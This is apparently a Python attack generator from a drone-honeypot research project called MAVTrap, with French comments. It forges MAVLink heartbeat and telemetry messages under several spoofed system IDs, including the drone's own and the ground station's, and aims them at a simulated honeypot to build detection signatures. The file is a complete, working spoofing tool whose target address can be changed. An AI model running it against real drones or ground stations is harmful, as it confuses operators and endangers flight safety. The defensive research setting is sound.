#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MAVTrap — Generateur d'attaque par SPOOFING d'identites systeme.

L'attaquant emet des messages MAVLink en se faisant passer pour PLUSIEURS
systemes sources differents dans un meme run, y compris l'identite du
drone lui-meme (systeme 1) et celle de la station de controle (255).
Le but est de brouiller l'identification des acteurs sur le canal.

Signature attendue : plusieurs systemes sources DISTINCTS en a2d dans un
seul run. C'est ce qui distingue le spoofing de l'injection, laquelle ne
garde qu'un seul systeme source.

PARAMETRAGE :
  --n-identities N   nombre d'identites usurpees (2, 5, 10...)
  --rotation         fast (change a chaque message) | slow (~toutes les 2 s)
  --rate N           messages par seconde (cadence moderee, pas un flood)
  --duration         duree en secondes

Cadre : environnement entierement simule (SITL), aucun systeme reel.

Lancement type :
  python3 attacks/spoof_identity.py --conn tcp:127.0.0.1:14560 \
          --n-identities 5 --rotation fast --rate 25 --duration 150
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve()
PROJECT_ROOT = HERE.parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

import config  # noqa: E402
from pymavlink import mavutil  # noqa: E402
from pymavlink.dialects.v20 import ardupilotmega as mavlink  # noqa: E402

M = mavutil.mavlink

# Pool deterministe d'identites usurpees. Inclut 1 (le drone lui-meme) et
# 255 (la station legitime), les usurpations les plus critiques.
IDENTITY_POOL = [1, 255, 100, 50, 42, 77, 200, 33, 150, 99]


def make_encoders(n: int):
    """Un encodeur MAVLink par identite usurpee (srcSystem distinct)."""
    encoders = []
    for sysid in IDENTITY_POOL[:n]:
        encoders.append(mavlink.MAVLink(None, srcSystem=sysid, srcComponent=1))
    return encoders


def encode_message(enc, kind: str, seq: int) -> bytes:
    """Forge un message au nom de l'identite portee par 'enc'."""
    if kind == "heartbeat":
        msg = enc.heartbeat_encode(M.MAV_TYPE_QUADROTOR, M.MAV_AUTOPILOT_ARDUPILOTMEGA,
                                   0, 0, M.MAV_STATE_ACTIVE)
    elif kind == "position":
        msg = enc.global_position_int_encode(seq, 100000, 200000, 30000, 10000, 0, 0, 0, 0)
    elif kind == "attitude":
        msg = enc.attitude_encode(seq, 0.1, 0.2, 0.3, 0.0, 0.0, 0.0)
    else:  # sys_status
        msg = enc.sys_status_encode(0, 0, 0, 500, 11000, -1, -1, 0, 0, 0, 0, 0, 0)
    return msg.pack(enc)


def main() -> int:
    ap = argparse.ArgumentParser(description="MAVTrap — attaque par spoofing d'identites")
    ap.add_argument("--conn", default=config.HONEYPOT_CONNECTION)
    ap.add_argument("--n-identities", type=int, default=5, dest="n",
                    help="nombre d'identites systeme usurpees")
    ap.add_argument("--rotation", default="fast", choices=["fast", "slow"])
    ap.add_argument("--rate", type=int, default=25, help="messages par seconde")
    ap.add_argument("--duration", type=float, default=150.0)
    args = ap.parse_args()

    n = max(2, min(args.n, len(IDENTITY_POOL)))
    print("=" * 60)
    print("MAVTrap — attaque par SPOOFING d'identites")
    print(f"  cible       : {args.conn}  (le honeypot)")
    print(f"  identites   : {n} -> {IDENTITY_POOL[:n]}")
    print(f"  rotation    : {args.rotation}   rate : {args.rate} msg/s")
    print(f"  duree       : {args.duration} s")
    print("=" * 60)

    try:
        master = mavutil.mavlink_connection(args.conn)
    except Exception as exc:
        print(f"ECHEC : connexion impossible ({exc}). Honeypot lance ?")
        return 1

    hb = master.wait_heartbeat(timeout=10)
    if hb is not None:
        print(f"[spoof] drone leurre detecte (systeme {master.target_system}).")
    else:
        print("[spoof] pas de HEARTBEAT, on usurpe quand meme.")

    encoders = make_encoders(n)
    msg_cycle = ["heartbeat", "position", "attitude", "sys_status"]

    deadline = time.time() + args.duration
    tick = 1.0 / max(1, args.rate)
    idx = 0          # index du message
    id_idx = 0       # index de l'identite courante
    last_rot = time.time()
    sent = 0

    print("[spoof] debut de l'usurpation...")
    while time.time() < deadline:
        now = time.time()
        # Choix de l'identite selon la politique de rotation.
        if args.rotation == "fast":
            id_idx = idx % n
        else:  # slow : on change d'identite toutes les ~2 secondes
            if now - last_rot >= 2.0:
                id_idx = (id_idx + 1) % n
                last_rot = now

        enc = encoders[id_idx]
        kind = msg_cycle[idx % len(msg_cycle)]
        try:
            master.write(encode_message(enc, kind, idx))
            sent += 1
        except Exception:
            pass
        idx += 1
        time.sleep(tick)

    print("-" * 60)
    print(f"[spoof] usurpation terminee : {sent} messages envoyes "
          f"au nom de {n} identites distinctes.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
